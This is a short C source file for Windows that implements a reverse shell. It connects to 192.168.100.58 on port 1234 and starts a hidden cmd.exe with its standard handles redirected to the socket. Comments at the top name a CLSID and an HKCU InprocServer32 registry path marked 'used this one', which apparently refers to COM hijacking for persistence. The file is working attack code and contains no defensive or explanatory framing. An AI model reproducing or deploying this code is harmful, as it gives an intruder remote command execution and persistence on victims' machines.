#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>

#include <stdio.h>


#pragma comment(lib, "ws2_32.lib")

//{00020424-0000-0000-C000-000000000046} used this one
//HKCU\Software\Classes\CLSID\{00020424-0000-0000-C000-000000000046}\InprocServer32


int ConnectRoutine() {


    WSADATA wsa;
    SOCKET sock;
    struct sockaddr_in target;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;

    // 1. Init Winsock
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        printf("WSAStartup failed: %d\n", WSAGetLastError());
        return 1;
    }

    // 2. Create socket and connect
    sock = WSASocketA(AF_INET, SOCK_STREAM, IPPROTO_TCP, NULL, 0, 0);
    if (sock == INVALID_SOCKET) {
        printf("socket failed: %d\n", WSAGetLastError());
        WSACleanup();
        return 1;
    }

    target.sin_family = AF_INET;
    target.sin_port = htons(1234);
    target.sin_addr.s_addr = inet_addr("192.168.100.58");

    if (WSAConnect(sock, (SOCKADDR*)&target, sizeof(target), NULL, NULL, NULL, NULL) == SOCKET_ERROR) {
        printf("connect failed: %d\n", WSAGetLastError());
        closesocket(sock);
        WSACleanup();
        return 1;
    }


    // 3. Redirect stdin/stdout/stderr to the socket
    //    (sockets are inheritable by default in Win32)
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdInput = (HANDLE)sock;
    si.hStdOutput = (HANDLE)sock;
    si.hStdError = (HANDLE)sock;
    si.wShowWindow = SW_HIDE;

    // 4. Spawn cmd.exe with redirected handles
    char cmd[] = "cmd.exe";
    if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE,
        0, NULL, NULL, &si, &pi)) {
        printf("CreateProcess failed: %lu\n", GetLastError());
        closesocket(sock);
        WSACleanup();
        return 1;
    }

    // 5. Wait for the shell to exit
    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    closesocket(sock);
    WSACleanup();
    return 0;


}

int main() {
    ConnectRoutine();
    return 0;
}